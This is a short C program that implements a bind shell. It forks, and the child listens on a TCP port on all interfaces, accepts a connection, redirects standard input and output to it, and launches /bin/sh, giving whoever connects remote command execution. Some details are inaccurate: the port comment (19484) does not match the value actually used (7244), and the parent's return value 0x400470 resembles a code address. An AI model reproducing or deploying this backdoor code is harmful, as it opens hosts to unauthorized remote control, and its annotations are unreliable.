#include <sys/socket.h>
#include <netinet/in.h>
#include <unistd.h>

int main() {
    int sockfd, connfd;

    // Step 1: Fork the process
    pid_t pid = fork();
    if (pid == 0) {
        // Child process will handle the socket logic
        sockfd = socket(AF_INET, SOCK_STREAM, 0);
        if (sockfd < 0) {
            return 1; // Exit child if socket fails
        }

        struct sockaddr_in saddr_in;
        saddr_in.sin_family = AF_INET;
        saddr_in.sin_port = htons(0x1C4C);  // Port 19484
        saddr_in.sin_addr.s_addr = htonl(INADDR_ANY);  // Bind to any local address

        // Bind socket to port
        bind(sockfd, (struct sockaddr*)&saddr_in, sizeof(saddr_in));

        // Listen on the socket
        listen(sockfd, 1);

        // Accept incoming connection
        connfd = accept(sockfd, NULL, NULL);

        // Redirect stdin, stdout, stderr to connfd
        for (int i = 2; i >= 0; i--) {
            dup2(connfd, i);
        }

        // Execute shell
        char *args[] = {"/bin/sh", "server", NULL};
        execve("/bin/sh", args, NULL);

        // Close the socket
        close(sockfd);
    } else if (pid > 0) {
        // Parent process: Exit or handle error, return 0x400470
        return 0x400470; // Or some meaningful exit/error code
    } else {
        // Fork failed
        return 1;
    }

    return 0;
}
